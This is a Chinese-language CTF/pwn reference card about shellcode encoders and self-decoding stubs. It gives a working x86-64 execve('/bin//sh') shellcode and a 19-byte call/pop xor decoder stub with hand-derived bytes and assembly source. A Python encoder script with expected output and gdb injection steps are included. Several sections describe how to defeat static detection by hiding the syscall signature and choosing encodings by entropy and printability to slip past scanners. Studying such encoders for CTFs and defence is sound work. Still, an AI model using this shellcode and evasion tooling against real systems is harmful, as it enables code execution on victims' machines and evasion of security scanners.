---
title: Shellcode 编码器与自解码 Stub（单字节密钥 / 可打印字符集）
categories: ["pwn"]
topics:
  - xor/add/sub 单字节密钥编码的数学与逆运算
  - 可打印 nibble 拆分编码与 2 倍膨胀
  - call/pop 取址与长度自描述 stub 的机器码构成
  - 坏字符消除与 (1-p)^N 命中概率估算
  - 编码后熵、可打印率与静态检测绕过
signals:
  - shellcode
  - encoder
  - bad chars
  - decoder stub
  - call pop
  - alphanumeric
  - xor 0x5a
load_when: 栈上/堆上的 shellcode 被坏字符过滤、长度受限或被静态扫描拦下，需要现场构造编码器与自解码 stub 时
---

# Shellcode 编码器与自解码 Stub（单字节密钥 / 可打印字符集）

> **适用版本** x86-64（i386 差异见变体）、binutils 2.38–2.44、Python 3.8–3.13、pwntools 4.11（仅标注处）
> **最后更新** 2026-12-04
> **覆盖** 四类编码器的编解码往返、19 字节自解码 stub 的逐字节构成、坏字符与熵的定量判据、汇编级验证方法
> **参考** Intel SDM Vol.2、felixcloutier x86 指令表、pwntools encoders 文档、Phrack 57

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**第一信号**：题面出现"过滤 `\x00`/`\x0a`/`\x20`"、"只允许 `[0-9A-Za-z]`"、"payload ≤ 64 字节"，或 `checksec` 显示栈可执行却 `gets` 只能读 32 字节——原始 shellcode 塞不进去，必须换成"编码载荷 + 自解码 stub"两段式。

```bash
python3 -c "sc=bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05');print(len(sc), sc.count(0), sc.hex())"
objdump -d -M intel ./chall | grep -E "movsx|lea .*rsi|sub .*0x"   # 找拷入点与过滤逻辑
python3 -c "print([hex(b) for b in open('payload.bin','rb').read() if b in (0,10,13,32,37)])"
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| 栈可执行但一放 payload 就崩 | 含 `\x00` 被 `strcpy`/`gets` 截断 | 用 xor 编码，密钥选在明文中不出现的字节 |
| 校验只允许字母数字 | 需要 alphanumeric 编码 | nibble 编码 + `and 0x0f` 解码，或 `sub/and` 构造 |
| 长度刚好超限几字节 | stub 固定 19 字节，膨胀率决定总长 | 缩壳：`push imm32; pop rdi` 可省 4 字节/处 |
| 运行后 `SIGILL` | 解出来的是数据非指令（密钥/长度错） | Python 里先复刻 stub 语义，比对解出的字节 |

---

## 核心知识点

### 单字节密钥：xor / add / sub 的数学与逆运算

对每个字节 `b`：`xor` 用 `b ^ k`（自逆，`(b^k)^k = b`），`add` 用 `(b+k) & 0xff`（逆 `(c-k) & 0xff`），`sub` 用 `(b-k) & 0xff`（逆 `(c+k) & 0xff`）。三者都是 256 阶置换，**熵恒定不变**（实测 4.23 → 4.23 bit/byte）。

**零字节消除的充要条件**：`xor` 编码后 `enc[i] == 0` 当且仅当 `plain[i] == k`，所以密钥只要选一个明文中不出现的字节即零 null；`add k` 后为 0 处满足 `plain[i] == (0-k) & 0xff`，`sub k` 则是 `plain[i] == k`。**坏字符概率**：长度 `N` 的载荷完全避开 `|B|` 个坏字符的概率 `P = (1 - |B|/256)^N`，`|B|=26, N=23` 时 `0.898^23 ≈ 0.087`，所以单字节密钥通常只有个位数成功率，得枚举 255 个密钥挑最干净的那个。

### 可打印字符集：nibble 拆分编码与 2 倍膨胀

把字节 `b` 拆成两个可打印字节：低位 `0x40|(b & 0x0f)` → `0x40–0x4f`（`@A..O`），高位 `0x50|(b >> 4)` → `0x50–0x5f`（`PQ.._`）；解码 `((hi & 0x0f) << 4) | (lo & 0x0f)`。23 字节载荷膨胀到 46 字节，可打印率 1.00，熵从 4.23 降到 4.19（符号空间压到 32 个，每字节信息上限 5 bit）。解码 stub 要"读两个写一个"，必须额外提供可写缓冲区指针（`pop rdi`），比 in-place 的 xor stub 多两条指令。

```python
nib_enc = lambda b: bytes(sum(([0x40 | (x & 0xF), 0x50 | (x >> 4)] for x in b), []))
nib_dec = lambda b: bytes(((b[i+1] & 0xF) << 4) | (b[i] & 0xF) for i in range(0, len(b), 2))
```

### call/pop 取址、长度自描述与 ModRM 编码

栈上 shellcode 地址在 ASLR 下未知，RIP 相对寻址的 `e8/e9` 后 4 字节位移又常含 `\x00`。通用解法是 **call/pop**：

```
eb 0c            jmp  0x0e            ; 跳过 back，直接到 call
5e               pop  rsi             ; back: 弹出 call 压入的返回地址 = 载荷首址
31 c9            xor  ecx, ecx
b1 17            mov  cl, 0x17        ; 长度自描述：23 字节
80 74 0e ff 5a   xor  byte [rsi+rcx-1], 0x5a
e2 f9            loop 0x07            ; dec ecx; jnz -> 逆序解完全部字节
e8 ef ff ff ff   call 0x02            ; 压入 0x13（载荷首址）后跳到 back
                 ; 以上 0x13 字节是 stub，其后紧跟 23 字节编码载荷
```

三个跳转的位移（`back=0x02`、`get=0x0e`、`payload=0x13`）：

| 指令 | 编码 | 位移 | 校验 |
|---|---|---|---|
| `jmp get` | `eb 0c` | `0x0e - (0x00+2) = 12` | ✓ |
| `loop .loop` | `e2 f9` | `0x07 - (0x0c+2) = -7` | ✓ |
| `call back` | `e8 ef ff ff ff` | `0x02 - (0x0e+5) = -17 = 0xffffffef` | ✓ |

`mov cl, 0x17` 把长度写进指令立即数，stub 与载荷**自描述、可拼接**：换载荷只改这一个字节（偏移 `0x06`）；超过 255 字节改用 `b9 imm32`（`mov ecx, imm32`，5 字节）。`80 /r ib` 对 r/m8 做立即数运算，reg 字段选操作（`/0=ADD`、`/4=AND`、`/5=SUB`、`/6=XOR`）；目标 `[rsi+rcx-1]` 的 ModRM = `01 110 100`（mod=01 有 disp8、rm=100 走 SIB），SIB = `00 001 110`（scale=1、index=rcx、base=rsi）= `0x0e`，disp8 = `0xff`：

| 语义 | 字节 | ModRM |
|---|---|---|
| `xor byte [rsi+rcx-1], 0x5a` | `80 74 0e ff 5a` | `0x74 = 01_110_100` |
| `add byte [rsi+rcx-1], 0x5a` | `80 44 0e ff 5a` | `0x44 = 01_000_100` |
| `sub byte [rsi+rcx-1], 0x5a` | `80 6c 0e ff 5a` | `0x6c = 01_101_100` |

换 add/sub 编码时 stub **只需替换这 1 个字节**（`0x74`→`0x44`/`0x6c`），长度与所有跳转不变——这是把编码器与 stub 解耦的关键设计。

### 编码后熵与检测绕过

Shannon 熵 `H = -Σ p_i·log₂ p_i`（bit/byte）。`xor/add/sub` 都是双射，`H` 与原文完全一致（23 字节小样本实测 4.23，样本量上限 `log₂23 ≈ 4.52`）；nibble 编码把符号空间压到 32 个，`H` 略降但可打印率 1.00。静态检测通常看四个量：

| 判据 | 原始 execve 载荷 | xor 0x5a | nibble |
|---|---|---|---|
| 可打印率 | 0.61 | 0.57 | 1.00 |
| 熵 (bit/byte) | 4.23 | 4.23 | 4.19 |
| `\x0f\x05` 明文 | 有 | 无（变 `55 5f`） | 无 |

`syscall` 的 `0f 05` 是最高频 YARA 特征；单字节 xor 把它变成 `0x55 0x5f`（`key=0x5a`），熵不变但特征消失。若扫描器用"高熵 + 可执行段"打分，`add 0x5a`（可打印率 0.13）比 xor 更低调；若扫"全可打印"，nibble 反而最显眼。

---

## 攻击链与解题流程

### Step 1：确认坏字符集与长度预算

**前提**：已能控制执行流，且知道输入被拷到哪里、能写多少字节。

```bash
python3 -c "sc=bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05');bad={0,10,13};print('hit=%s'%[hex(b) for b in sc if b in bad])"
python3 -c "print('avail=64 stub=19 slack=%d' % (64-19-23))"
```

**失败分支**：`slack` 为负 → 载荷本身超预算，先缩载荷（`/bin//sh` 用 `mov rbx, imm64` 压到 8 字节、`cdq` 代替 `xor edx,edx`、`push imm32; pop rdi` 代替 `mov rdi, imm32`），再谈编码。

### Step 2：按明文挑密钥，优先零坏字符

**前提**：坏字符集已知，载荷字节已知。

```bash
python3 -c "sc=bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05');bad={0,10,13};ok=[k for k in range(1,256) if not any((b^k) in bad for b in sc)];print('keys=%d first=%s'%(len(ok),[hex(k) for k in ok[:5]]))"
```

**失败分支**：`keys=0` 说明单字节密钥无解，改用两段式（前 8 字节 key1、后段 key2，stub 里两个循环）或换 nibble 编码。

### Step 3：拼 stub + 载荷并本地复刻解码

**前提**：密钥与长度已定，19 字节 stub 已按上表算好跳转位移。

```bash
python3 -c "stub=bytes.fromhex('eb0c5e31c9b11780740eff5ae2f9e8efffffff');sc=bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05');print('total=%d stub_cl=%d off=%d'%(len(stub)+len(sc),stub[6],len(sc)))"
```

**失败分支**：`stub_cl` 与载荷长度不符 → 尾部解出垃圾、执行到 `SIGILL`；改 `mov cl` 那一字节（stub 偏移 `0x06`，`mov cl` 的立即数在 `0x07`）即可。

### Step 4：汇编级交叉验证

**前提**：本机有 `gcc` 与 `objdump`（只有 Python 时走 Step 5 的纯 Python 复刻路径）。

```bash
gcc -c stub.S -o stub.o && objdump -d -M intel stub.o    # stub.S 源码见「最小可复现示例」
objdump -d stub.o | head -3                              # AT&T 默认语法，字节应完全一致
```

**失败分支**：`objdump` 显示 `jmp` 目标不是 `call` → `eb 0c` 位移算错（应为 `get - (jmp + 2)`）；`loop` 目标错 → `e2 f9` 的 `-7` 应等于 `loop 下一条 - .loop`；出现 `add %al,(%rax)` 这类乱码 → 起址不在 stub 首字节，用 `--start-address` 重新反汇编。

### Step 5：注入并观察首条指令

**前提**：目标进程已能跳到载荷（栈可执行，或已 `mprotect` 成 `PROT_EXEC`）。

```bash
gdb -q ./chall -ex "b *0x4011a0" -ex run -ex "x/24xb \$rsp" -ex "si 6" -ex "x/24i \$rip" -q
```

**失败分支**：`x/24i` 显示的还是 `xor/add` 而不是 `pop rsi` 那套 → 起跳点偏了（少了 `jmp` 的 2 字节）；`loop` 后仍跑飞 → `info registers rsi` 确认它指向载荷首字节而非栈顶。

---

## 常见变体与绕过

- **多字节滚动密钥**：`enc[i] = plain[i] ^ key[i % len(key)]`，熵不变但坏字符分布更好压；stub 需额外 key 指针与循环变量。
- **alphanumeric 编码（`[0-9A-Za-z]`）**：先 `sub/and` 把任意字节映射进 62 字符集，解码 stub 用 `sub eax, imm32` 逐段还原；Phrack 57 的做法是在 `0x30–0x7a` 内构造等价指令序列。
- **运算替换缩壳**：`xor eax,eax` 比 `mov eax,0` 少 3 字节、`cdq` 比 `xor edx,edx` 少 1 字节、`push imm32; pop rdi` 比 `mov rdi,imm32` 少 1 字节且无 `\x00`。
- **i386 差异**：无 `rsi` 用 `esi`；`call/pop` 弹出 4 字节返回地址，stub 可缩到 14 字节；`loop` 仍是 `e2 rel8`。

---

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 | 本机实测 |
|---|---|---|---|
| Python | 3.12.6 | `apt-get install -y python3` | 是（本机解释器名 `python`，命令按 Linux 写 `python3`） |
| gcc（汇编器） | 14.2.0 (MinGW-w64) | `apt-get install -y gcc` | 是（`.S`→`.o`，Intel/AT&T 语法均可） |
| objdump / objcopy | binutils 2.44 | `apt-get install -y binutils` | 是（反汇编与手工字节逐条一致） |
| pwntools | 4.11.0 | `pip install pwntools==4.11.0` | **否：本机未安装**，故全部示例改用纯标准库实现 |
| gdb + pwndbg | gdb 14 / pwndbg 2024.08 | `apt-get install -y gdb` + `pip install pwndbg` | **否：需 Linux 目标进程** |

### 最小可复现示例

`enc_demo.py`——四条编码器链的往返、坏字符/可打印率/熵统计，以及 stub 语义的 Python 复刻（本机无目标进程，用它替代实跑）：

```python
#!/usr/bin/env python3
# 单字节密钥编码器(xor/add/sub) + nibble 可打印编码器 + call/pop 解码 stub，纯标准库
import math

SC = bytes.fromhex("4831f65648bf2f62696e2f2f736857545f6a3b58990f05")   # execve("/bin//sh",0,0)
KEY = 0x5A
STUB = bytes.fromhex("eb0c5e31c9b11780740eff5ae2f9e8efffffff")       # 19 字节 stub

def xor_enc(b, k=KEY): return bytes(x ^ k for x in b)
def add_enc(b, k=KEY): return bytes((x + k) & 0xFF for x in b)
def sub_enc(b, k=KEY): return bytes((x - k) & 0xFF for x in b)
def add_dec(b, k=KEY): return bytes((x - k) & 0xFF for x in b)
def sub_dec(b, k=KEY): return bytes((x + k) & 0xFF for x in b)
def nib_enc(b): return bytes(sum(([0x40 | (x & 0xF), 0x50 | (x >> 4)] for x in b), []))
def nib_dec(b): return bytes(((b[i + 1] & 0xF) << 4) | (b[i] & 0xF) for i in range(0, len(b), 2))

def stub_decode(enc, key=KEY):                     # 复刻 stub：dec ecx 后异或 [rsi+rcx-1]
    buf, rcx = bytearray(enc), len(enc)
    while rcx:
        buf[rcx - 1] ^= key
        rcx -= 1
    return bytes(buf)

def ent(b):                                        # Shannon 熵，bit/byte
    ns = [b.count(i) for i in range(256)]
    return -sum((n / len(b)) * math.log2(n / len(b)) for n in ns if n)

print("payload = %s  len=%d  null=%d  entropy=%.2f" % (SC.hex(), len(SC), SC.count(0), ent(SC)))
for name, enc, dec in [("xor 0x5a", xor_enc(SC), xor_enc), ("add 0x5a", add_enc(SC), add_dec),
                       ("sub 0x5a", sub_enc(SC), sub_dec), ("nibble", nib_enc(SC), nib_dec)]:
    print("%-9s len=%3d null=%d printable=%.2f entropy=%.2f roundtrip=%s"
          % (name, len(enc), enc.count(0), sum(0x20 <= x < 0x7F for x in enc) / len(enc),
             ent(enc), dec(enc) == SC))
enc = xor_enc(SC)
print("xor hex  = %s" % enc.hex())
print("nib hex  = %s" % nib_enc(SC).hex())
print("stub     = %s  len=%d  cl=%d" % (STUB.hex(), len(STUB), STUB[6]))
print("emulate  = %s  ==payload: %s" % (stub_decode(enc).hex(), stub_decode(enc) == SC))
print("wrongkey = %s  ==payload: %s" % (stub_decode(enc, 0x41)[:8].hex(), stub_decode(enc, 0x41) == SC))
print("total    = %d bytes (stub %d + enc %d)" % (len(STUB) + len(enc), len(STUB), len(enc)))
```

```bash
# 期望输出:（python3 enc_demo.py，Python 3.12.6 实跑）
payload = 4831f65648bf2f62696e2f2f736857545f6a3b58990f05  len=23  null=0  entropy=4.23
xor 0x5a  len= 23 null=0 printable=0.57 entropy=4.23 roundtrip=True
add 0x5a  len= 23 null=0 printable=0.13 entropy=4.23 roundtrip=True
sub 0x5a  len= 23 null=0 printable=0.09 entropy=4.23 roundtrip=True
nibble    len= 46 null=0 printable=1.00 entropy=4.19 roundtrip=True
xor hex  = 126bac0c12e575383334757529320d0e05306102c3555f
nib hex  = 48544153465f465548544f5b4f52425649564e564f524f5243574856475544554f554a564b53485549594f504550
stub     = eb0c5e31c9b11780740eff5ae2f9e8efffffff  len=19  cl=23
emulate  = 4831f65648bf2f62696e2f2f736857545f6a3b58990f05  ==payload: True
wrongkey = 532aed4d53a43479  ==payload: False
total    = 42 bytes (stub 19 + enc 23)
```

用 `gcc -c` 汇编同一份 stub 做交叉验证（本机实测，`objdump` 字节与上表手算完全一致）：

```bash
cat > stub.S <<'EOF'
.intel_syntax noprefix
.text
.globl _start
_start:
    jmp  get
back:
    pop  rsi
    xor  ecx, ecx
    mov  cl, 0x17
.loop:
    xor  byte ptr [rsi+rcx-1], 0x5a
    loop .loop
get:
    call back
EOF
gcc -c stub.S -o stub.o && objdump -d -M intel stub.o
```

```bash
# 期望输出:（gcc 14.2.0 + objdump 2.44 实跑）
0000000000000000 <_start>:
   0:	eb 0c                	jmp    e <get>
0000000000000002 <back>:
   2:	5e                   	pop    rsi
   3:	31 c9                	xor    ecx,ecx
   5:	b1 17                	mov    cl,0x17
0000000000000007 <.loop>:
   7:	80 74 0e ff 5a       	xor    BYTE PTR [rsi+rcx*1-0x1],0x5a
   c:	e2 f9                	loop   7 <.loop>
000000000000000e <get>:
   e:	e8 ef ff ff ff       	call   2 <back>
```

`objdump -d stub.o`（AT&T 默认语法）给出同样的字节：`xorb $0x5a,-0x1(%rsi,%rcx,1)`、`addb`、`subb` 分别对应 `0x74/0x44/0x6c` 三个 ModRM。注意 `objcopy -O binary -j .text` 抽出的是 32 字节——COFF 把节补齐到 `0x20`，真实长度以反汇编末地址 `0xe + 5 = 0x13` 为准。若改用 pwntools 生成初始载荷，块首必须标注依赖：

```python
# needs: pwntools==4.11.0
from pwn import asm, context, shellcraft
context.clear(arch="amd64")
print(len(asm(shellcraft.sh())), asm(shellcraft.sh())[:8].hex())   # 约 23–48 字节，本机未实测
```

---

## 易错点与验证

| 现象 | 原因 | 验证方式 |
|---|---|---|
| 解码后尾部乱码 | `mov cl, N` 的 N 与实际载荷长度不符 | `stub[6] == len(enc)`，或 Python 复刻比对 |
| `jmp` 后没落在 `call` 上 | `eb 0c` 位移按 `get - (jmp+2)` 算错 | `objdump -d` 看 `jmp e <get>` 的标号 |
| `loop` 只跑一次 | `e2 f9` 的 `-7` 应等于 `loop 下一条 - .loop` | 反汇编显示 `loop 7 <.loop>` |
| 进入 stub 立刻 `SIGILL` | `pop rsi` 前没有 `call`，弹的是垃圾 | 断在 stub 首字节，`x/2i $rip` 应是 `jmp` 而非 `pop` |
| 编码后仍有 `\x0a` | 密钥使某明文字节映射到 `\x0a` | `[hex(b) for b in enc if b in bad]` 应为空 |

---

## 进阶方向

1. **自校验 stub**：解完再算一次 xor 校验和与硬编码常量比较，失败则 `exit`；调试期能立刻区分"密钥错"与"起跳点错"。
2. **多段解码 + 交叉跳转**：载荷切两段各用不同密钥，stub 里两个循环交替执行，`0f 05` 只出现在解压后的第二段，静态特征被拆散。
3. **熵与长度的权衡**：nibble 把熵降到 4.19 但长度 ×2；只看熵阈值的检测器反而更怕"高熵短载荷"——按目标检测器选编码，而不是按习惯。

---

## 参考来源

- [Intel 64 and IA-32 Architectures Software Developer Manuals（Vol.2 指令编码）](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html) —— 访问于 2026-12-04
- [felixcloutier x86/x64 指令参考](https://www.felixcloutier.com/x86/) —— 访问于 2026-12-04
- [GNU as（gas）手册 — Intel 与 AT&T 语法](https://sourceware.org/binutils/docs/as/) —— 访问于 2026-12-04
- [pwntools — Encoders 文档](https://docs.pwntools.com/en/stable/encoders.html) —— 访问于 2026-12-04
- [Phrack 57 — Writing ia32 alphanumeric shellcodes](https://phrack.org/issues/57/15.html) —— 访问于 2026-12-04
- [x86-64 系统调用号表 syscall_64.tbl](https://github.com/torvalds/linux/blob/master/arch/x86/entry/syscalls/syscall_64.tbl) —— 访问于 2026-12-04
